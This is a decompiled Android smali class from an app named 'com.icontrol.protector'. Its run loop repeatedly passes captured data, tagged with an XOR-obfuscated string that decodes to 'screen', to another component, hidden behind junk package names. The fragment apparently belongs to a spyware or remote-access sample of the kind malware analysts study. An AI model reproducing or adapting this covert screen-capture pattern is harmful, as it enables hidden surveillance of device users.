.class Lcom/icontrol/protector/WorkServices$d$d;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/WorkServices$d;->g(Landroid/content/Context;I)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Landroid/content/Context;


# direct methods
.method constructor <init>(Landroid/content/Context;)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/WorkServices$d$d;->e:Landroid/content/Context;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 5

    :cond_0
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    sput-wide v0, Lcom/icontrol/protector/WorkServices$d;->g:J

    const-wide/16 v0, 0x1

    :try_start_0
    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    :try_start_1
    invoke-static {}, Lcom/icontrol/protector/s;->k0()[B

    move-result-object v0

    if-eqz v0, :cond_1

    iget-object v1, p0, Lcom/icontrol/protector/WorkServices$d$d;->e:Landroid/content/Context;

    invoke-static {v1}, Lcom/icontrol/protector/d0;->x(Landroid/content/Context;)Lcom/icontrol/protector/d0;

    move-result-object v1

    iget-object v2, p0, Lcom/icontrol/protector/WorkServices$d$d;->e:Landroid/content/Context;

    const/4 v3, 0x6

    new-array v3, v3, [B

    fill-array-data v3, :array_0

    const/16 v4, 0x8

    new-array v4, v4, [B

    fill-array-data v4, :array_1

    invoke-static {v3, v4}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v1, v2, v0, v3}, Lcom/icontrol/protector/d0;->i(Landroid/content/Context;[BLjava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    :catch_1
    move-exception v0

    invoke-virtual {v0}, Ljava/lang/Throwable;->printStackTrace()V

    :cond_1
    :goto_0
    iget-object v0, p0, Lcom/icontrol/protector/WorkServices$d$d;->e:Landroid/content/Context;

    sget-object v1, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ce;->Z:Ljava/lang/String;

    const/4 v2, 0x0

    invoke-static {v0, v1, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v0

    if-nez v0, :cond_0

    return-void

    :array_0
    .array-data 1
        0x5bt
        0x18t
        -0x21t
        0x1et
        -0x35t
        -0x4t
    .end array-data

    nop

    :array_1
    .array-data 1
        0x28t
        0x7bt
        -0x53t
        0x7bt
        -0x52t
        -0x6et
        0xet
        0x78t
    .end array-data
.end method
